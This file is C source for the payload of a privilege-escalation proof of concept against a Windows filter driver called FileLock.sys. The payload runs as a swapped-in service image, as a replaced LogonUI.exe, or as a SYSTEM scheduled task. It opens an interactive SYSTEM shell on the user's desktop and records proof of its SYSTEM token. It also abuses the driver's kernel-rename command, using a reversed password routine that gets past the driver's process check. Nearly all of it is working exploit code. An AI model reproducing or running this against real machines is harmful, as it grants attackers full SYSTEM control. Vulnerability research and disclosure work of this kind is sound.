/*
 * payload_exe.c - SYSTEM proof-of-execution payload for the FileLock.sys
 * LPE PoC (filelock_lpe.c). Designed to run either:
 *   a) as a restarted service image (SCM recovery restart after the PoC
 *      swaps the binary),
 *   b) as the replaced %SystemRoot%\System32\LogonUI.exe, launched by
 *      winlogon as SYSTEM at the Welcome screen (method=logonui) - in that
 *      case it also performs the self-heal: two kernel renames through the
 *      same vulnerable port put the real LogonUI.exe back, per the
 *      restore-job file the user-mode PoC left behind, or
 *   c) as a Task Scheduler action with a S-1-5-18 principal.
 *
 * What it does:
 *   1. Writes %PUBLIC%\fl_lpe_proof.txt with the running token's SID and
 *      name (must be S-1-5-18 / NT AUTHORITY\SYSTEM) plus a per-run nonce
 *      the PoC uses to detect a fresh execution.
 *   2. Opens an interactive cmd.exe on the active console session by
 *      duplicating the SYSTEM token, moving it to the console session
 *      (NtSetInformationToken/TokenSessionId, needs SeTcbPrivilege that
 *      SYSTEM holds) and calling CreateProcessAsUser.
 *   3. If %PUBLIC%\fl_lpe_job.ini exists (method=logonui), restores the
 *      swapped files through the driver's kernel rename (cmd 0x54).
 *   4. If launched by the SCM, services a minimal start/stop handshake so
 *      the service does not hang in START_PENDING.
 *
 * Build:  x86_64-w64-mingw32-gcc -O2 -Wall -o filelock_payload.exe payload_exe.c -ladvapi32 -lfltlib
 * MSVC:   cl /W3 /O2 payload_exe.c advapi32.lib fltlib.lib
 */
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <sddl.h>
#include <stdarg.h>
#include <fltuser.h>
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
/* Token class values; literals so the payload does not depend on the
 * enum being present/complete in every windows.h version. */
#define TOK_USER      1   /* TOKEN_USER          */
#define TOK_SESSION   12  /* TOKEN_SESSION_ID    */
#define TOK_ELEVATION 20  /* TOKEN_ELEVATION     */

typedef struct { DWORD TokenIsElevated; } TOK_ELEV;
typedef struct { SID_AND_ATTRIBUTES User; } TOK_USER_S;

static volatile LONG g_work_done = 0;

/* ------------------------------------------------------------ proof ---- */
static void write_proof(void)
{
    char pub[MAX_PATH] = "", path[MAX_PATH] = "";
    char sidStr[64] = "?", user[128] = "?", dom[128] = "";
    DWORD elev = 0, sess = 0, dch = sizeof dom, cch = sizeof user;
    SID_NAME_USE u;

    if (!GetEnvironmentVariableA("PUBLIC", pub, sizeof pub) || !pub[0])
        strcpy(pub, "C:\\Users\\Public");
    _snprintf(path, sizeof path, "%s\\fl_lpe_proof.txt", pub);
    DeleteFileA(path);

    HANDLE tok;
    if (OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &tok)) {
        BYTE buf[512];
        DWORD ret = 0;
        if (GetTokenInformation(tok, (TOKEN_INFORMATION_CLASS)TOK_USER,
                                buf, sizeof buf, &ret)) {
            PSID sid = ((TOK_USER_S *)buf)->User.Sid;
            LPSTR s = NULL;
            if (ConvertSidToStringSidA(sid, &s)) {
                strncpy(sidStr, s, sizeof sidStr - 1);
                LocalFree(s);
            }
            LookupAccountSidA(NULL, sid, user, &cch, dom, &dch, &u);
        }
        TOK_ELEV te;
        if (GetTokenInformation(tok, (TOKEN_INFORMATION_CLASS)TOK_ELEVATION,
                                &te, sizeof te, &ret))
            elev = te.TokenIsElevated;
        ProcessIdToSessionId(GetCurrentProcessId(), &sess);
        CloseHandle(tok);
    }

    FILE *f = fopen(path, "w");
    if (!f) return;
    fprintf(f,
            "[filelock_lpe] payload executed\n"
            "user=%s\\%s\nsid=%s\nelevated=%lu\npid=%lu\nsession=%lu\nnonce=%lu\n",
            dom[0] ? dom : "NT AUTHORITY", user, sidStr, elev,
            (unsigned long)GetCurrentProcessId(), (unsigned long)sess,
            (unsigned long)(GetTickCount() ^ (DWORD)(UINT_PTR)&elev));
    fclose(f);
}

/* ------------------------------------------------- SYSTEM shell ---- */
typedef DWORD (WINAPI *WTS_CONSOLE_FN)(void);
typedef LONG (WINAPI *NT_SET_TOKEN_FN)(HANDLE, ULONG, PVOID, ULONG);

static void spawn_console_shell(void)
{
    HANDLE tok = NULL, prim = NULL;
    PROCESS_INFORMATION pi;
    STARTUPINFOA si;
    DWORD cur = 0, console = 0xFFFFFFFFu;

    if (!OpenProcessToken(GetCurrentProcess(),
                          TOKEN_QUERY | TOKEN_DUPLICATE | TOKEN_ASSIGN_PRIMARY, &tok))
        return;
    if (!DuplicateTokenEx(tok,
                          TOKEN_QUERY | TOKEN_ASSIGN_PRIMARY | TOKEN_IMPERSONATE,
                          NULL, SecurityImpersonation, TokenPrimary, &prim)) {
        CloseHandle(tok);
        return;
    }
    ProcessIdToSessionId(GetCurrentProcessId(), &cur);

    WTS_CONSOLE_FN wts = (WTS_CONSOLE_FN)(uintptr_t)
        GetProcAddress(GetModuleHandleA("kernel32.dll"), "WTSGetActiveConsoleSessionId");
    if (wts) console = wts();

    /* Move the SYSTEM primary token into the user's console session so the
     * shell lands on the visible desktop (SeTcbPrivilege: SYSTEM holds it). */
    if (console != 0xFFFFFFFFu && console != cur) {
        NT_SET_TOKEN_FN setinf = (NT_SET_TOKEN_FN)(uintptr_t)
            GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtSetInformationToken");
        if (setinf) setinf(prim, TOK_SESSION, &console, sizeof console);
    }

    memset(&si, 0, sizeof si);
    si.cb = sizeof si;
    si.lpDesktop = "winsta0\\default";
    memset(&pi, 0, sizeof pi);
    BOOL ok = CreateProcessAsUserA(prim, "C:\\Windows\\System32\\cmd.exe",
               "C:\\Windows\\System32\\cmd.exe /K title [SYSTEM] FileLock.sys LPE PoC",
               NULL, NULL, FALSE, CREATE_NEW_CONSOLE | CREATE_NEW_PROCESS_GROUP,
               NULL, NULL, &si, &pi);
    if (ok) {
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    } else if (CreateProcessA("C:\\Windows\\System32\\cmd.exe",
               "cmd /K title SYSTEM-session0-shell", NULL, NULL, FALSE,
               CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi)) {
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    CloseHandle(prim);
    CloseHandle(tok);
}

/* ---------------- self-heal for method=logonui (kernel renames) -------------
 * The user-mode PoC replaced LogonUI.exe with this image and forced a logoff;
 * winlogon launched us as SYSTEM at the Welcome screen. If a restore job
 * exists (%PUBLIC%\fl_lpe_job.ini, written by the PoC), undo the swap through
 * the driver's own kernel rename (cmd 0x54) - the only path that reliably
 * moves the still-running image aside - then delete the job. Diagnostics go
 * to %PUBLIC%\fl_lpe_restore.log (kept separate: write_proof truncates).  */

#pragma pack(push, 1)
typedef struct { int32_t cmd; int32_t pad; wchar_t p1[0x400]; wchar_t p2[0x400]; uint32_t flag; } FLM;
typedef struct { int32_t cmd; int32_t pad; uint32_t pid; uint32_t pwd; } FLR;
#pragma pack(pop)
_Static_assert(sizeof(FLM) == 0x100c, "FLM size");

/* same arithmetic as the orchestrator's relate_password() */
static uint32_t relate_password(uint32_t pid)
{
    uint32_t r13 = pid, ebp = 0x450e, esi, ebx, edi, r12, ecx, r8, eax;
    int32_t edx;
    esi = ((r13 + 0x450e) ^ 0xfffff6fdu) | 0x56b4;
    esi += 0x1221;
    ebx = r13 & ebp;
    edi = 0x122u << (r13 & 31);
    r12 = 0x123u - ((((esi - 0x50) & 0x202) | 0xe90f4));
    ebx = (ebx ^ r12) | 0x13bb;
    ebp -= ebx;
    ecx = ebp - r13;
    r8  = ebp * 18;
    edx = (int32_t)(((int64_t)(int32_t)r8 * 0x2aaaaaabLL) >> 32);
    edx >>= 2;
    edx += (int32_t)((uint32_t)edx >> 31);
    r8 -= (uint32_t)edx * 24;
    eax = (ebp + r13 + 0xb9) & 0x122;
    r8  = ((r8 & 0x110) ^ eax) & esi;
    r8 ^= ebp + 0x119;
    r8 |= (ecx + 0x122) & (ebp - 0x1165);
    r8 |= (ebp + 0x1055) & edi & r12;
    return r8;
}

static void log_line(const char *fmt, ...)
{
    char path[MAX_PATH], line[512], pub[MAX_PATH] = "";
    va_list ap;
    if (!GetEnvironmentVariableA("PUBLIC", pub, sizeof pub) || !pub[0])
        strcpy(pub, "C:\\Users\\Public");
    _snprintf(path, sizeof path, "%s\\fl_lpe_restore.log", pub);
    va_start(ap, fmt);
    _vsnprintf(line, sizeof line, fmt, ap);
    va_end(ap);
    FILE *f = fopen(path, "a");
    if (!f) return;
    strcat(line, "\r\n");
    fputs(line, f);
    fclose(f);
}

static int ini_val(const char *buf, const char *key, char *out, int cch)
{
    const char *p = strstr(buf, key);
    int i = 0;
    if (!p) return 0;
    p += strlen(key);
    while (p[i] && p[i] != '\r' && p[i] != '\n' && i < cch - 1) { out[i] = p[i]; i++; }
    out[i] = 0;
    return i > 0;
}

/* the driver consumes path fields verbatim as NT paths (ZwCreateFile does
 * no DOS-device map), so prepend \??\ unless already present. Job paths
 * come from the PoC as full Win32 paths (< MAX_PATH). */
static void put_nt(const char *a, wchar_t *out)
{
    char tmp[1024];
    if (a[0] == 0x5c && a[1] == 0x3f && a[2] == 0x3f && a[3] == 0x5c)
        _snprintf(tmp, sizeof tmp, "%s", a);
    else
        _snprintf(tmp, sizeof tmp, "\\??\\%s", a);
    tmp[sizeof tmp - 1] = 0;
    MultiByteToWideChar(CP_ACP, 0, tmp, -1, out, 0x400);
}

/* kernel rename (cmd 0x54) with automatic PID-gate takeover on refusal */
static void krename_gate(HANDLE port, const char *srcA, const char *dstA, int replace)
{
    FLM *m = (FLM *)malloc(sizeof *m);
    DWORD ret = 0;
    if (!m) return;
    memset(m, 0, sizeof *m);
    m->cmd  = 0x54;
    m->flag = replace ? 1u : 0u;
    put_nt(srcA, m->p1);
    put_nt(dstA, m->p2);
    HRESULT hr = FilterSendMessage(port, m, sizeof *m, NULL, 0, &ret);
    if (hr == (HRESULT)(0xC000000D | 0x10000000)) {
        FLR rm;
        memset(&rm, 0, sizeof rm);
        rm.cmd = 0x0a;
        rm.pid = GetCurrentProcessId();
        rm.pwd = relate_password(rm.pid);
        FilterSendMessage(port, &rm, sizeof rm, NULL, 0, &ret);
        hr = FilterSendMessage(port, m, sizeof *m, NULL, 0, &ret);
    }
    log_line("[restore] 0x54 %.60s -> %.60s : 0x%08lx", srcA, dstA, (unsigned long)hr);
    free(m);
}

static void restore_if_job(void)
{
    char pub[MAX_PATH], job[MAX_PATH], buf[2048];
    char r1s[300], r1d[300], r2s[300], r2d[300];
    HANDLE port = NULL;
    DWORD n = 0;

    if (!GetEnvironmentVariableA("PUBLIC", pub, sizeof pub) || !pub[0])
        strcpy(pub, "C:\\Users\\Public");
    _snprintf(job, sizeof job, "%s\\fl_lpe_job.ini", pub);

    FILE *f = fopen(job, "rb");
    if (!f) return;                     /* not a method=logonui launch */
    n = (DWORD)fread(buf, 1, sizeof buf - 1, f);
    fclose(f);
    buf[n] = 0;

    log_line("[restore] job seen; we are %s as SYSTEM - undoing the LogonUI swap",
             "LogonUI.exe");
    if (!(ini_val(buf, "REN1_SRC=", r1s, sizeof r1s) &&
          ini_val(buf, "REN1_DST=", r1d, sizeof r1d) &&
          ini_val(buf, "REN2_SRC=", r2s, sizeof r2s) &&
          ini_val(buf, "REN2_DST=", r2d, sizeof r2d))) {
        log_line("[restore] malformed job; leaving it in place");
        return;
    }
    if (FAILED(FilterConnectCommunicationPort(L"\\eFileLockPort", 0, NULL, 0, NULL, &port))) {
        log_line("[restore] port gone (driver stopped?) - cannot self-restore; "
                 "move the backup back manually");
        return;
    }
    krename_gate(port, r1s, r1d, 0);    /* running payload-image -> junk */
    krename_gate(port, r2s, r2d, 0);    /* real LogonUI.exe    -> System32 */
    CloseHandle(port);
    DeleteFileA(job);
    log_line("[restore] done; original LogonUI.exe should be back in System32");
}

static void do_work(void)
{
    if (InterlockedCompareExchange(&g_work_done, 1, 0) != 0) return;
    write_proof();
    spawn_console_shell();
}

/* --------------------------------------------------- service glue ---- */
/* When the SCM starts us as a service we must answer its status queries;
 * report RUNNING, do the work, then STOPPED (a clean stop does not
 * re-trigger the recovery actions, so we do not loop). */

static SERVICE_STATUS        g_ss  = { 16 /* SERVICE_WIN32_OWN */, 0, 0, 0, 0, 0, 0 };
static SERVICE_STATUS_HANDLE g_ssh;

static void report(DWORD state, DWORD wait)
{
    if (!g_ssh) return;
    g_ss.dwCurrentState = state;
    g_ss.dwWaitHint     = wait;
    SetServiceStatus(g_ssh, &g_ss);
}

static void WINAPI ctrl(DWORD code)
{
    if (code == SERVICE_CONTROL_STOP || code == SERVICE_CONTROL_SHUTDOWN)
        report(SERVICE_STOPPED, 0);
}

static void WINAPI svc_main(DWORD argc, LPSTR *argv)
{
    (void)argc; (void)argv;
    g_ssh = RegisterServiceCtrlHandlerA("FileLockLpePayload", ctrl);
    report(SERVICE_START_PENDING, 10000);
    do_work();
    report(SERVICE_RUNNING, 0);
    Sleep(500);
    report(SERVICE_STOPPED, 0);
}

int main(void)
{
    /* Self-heal FIRST when method=logonui staged us: winlogon is waiting on
     * this very process as LogonUI.exe, so putting the real binary back is
     * more urgent than anything else. No-op when no restore job exists. */
    restore_if_job();

    /* non-SCM launch paths (task / LogonUI): then do the proof work. */
    do_work();

    /* SCM launch path: this blocks until the service reports stopped.
     * It fails fast with ERROR_FAILED_SERVICE_OPERATION when we were not
     * started by the SCM. */
    SERVICE_TABLE_ENTRYA tbl[2];
    tbl[0].lpServiceName = "FileLockLpePayload";
    tbl[0].lpServiceProc = svc_main;
    tbl[1].lpServiceName = NULL;
    tbl[1].lpServiceProc = NULL;
    StartServiceCtrlDispatcherA(tbl);

    Sleep(1500);            /* grace period for the detached shell */
    return 0;
}
